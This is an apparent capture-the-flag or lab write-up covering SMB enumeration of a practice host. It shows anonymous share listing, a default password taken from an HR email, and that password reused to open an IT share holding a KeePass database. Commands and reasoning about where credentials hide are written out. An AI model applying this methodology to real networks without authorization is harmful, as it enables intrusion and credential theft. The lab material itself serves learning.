# Phase 2: SMB Enumeration & Initial Foothold

## Goal

With only SMB/RPC/RDP open, check for null/anonymous access before trying anything else —> it's
the lowest-effort, highest-value check.

## Commands run

```bash
smbclient -L //10.0.26.184/ -N
```

**Result — shares visible:**

```
ADMIN$    Disk   Remote Admin
C$        Disk   Default share
HR        Disk
IPC$      IPC    Remote IPC
IT        Disk
```

```bash
# IT share — denied
smbclient //10.0.26.184/IT -N
# → NT_STATUS_ACCESS_DENIED

# HR share — allowed
smbclient //10.0.26.184/HR -N
```

**HR share contents:**

```
employees.eml
New_Employees.pdf
PerformanceReport.pdf
Recommendation.doc
```

Downloaded everything:

```
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
```

## What the files contained

Reading `employees.eml` (plain text — no extraction tool needed) revealed a **default
password used for new employees**:

```
MegaCorp2026!
```

Also attempted null RPC enumeration for a user list, which did **not** work here (unlike anonymous
SMB, which did):

```bash
rpcclient -U "" -N 10.0.26.184
# → NT_STATUS_ACCESS_DENIED
```

## Credential validation

```bash
smbclient //10.0.26.184/IT -U 'tim.torner%MegaCorp2026!'
```

This worked — `tim.torner`'s name/format was inferred from the HR documents, and the leaked
default password unlocked access to the previously-denied `IT` share.

**IT share contents:**

```
cisco_b_install-guide.pdf
Database.kdb          ← KeePass 1.x password database
Exchange_migration.pdf
PsExec64.exe
putty.exe
readerdc_es_xa_crd_install.exe
Service proposal.pdf
```

## Reasoning

- Anonymous/null access often fails for RPC but succeeds for SMB shares (or vice versa) —
  don't assume one blocked path means everything is blocked. Test each service's anonymous
  access independently.
- HR shares in corporate-themed labs are a classic place to find onboarding documents with
  default credentials — always worth checking first when accessible anonymously.
- The presence of a `.kdb` file (legacy KeePass database) immediately signals "this is a
  credential store, not just random files" and becomes the next target.
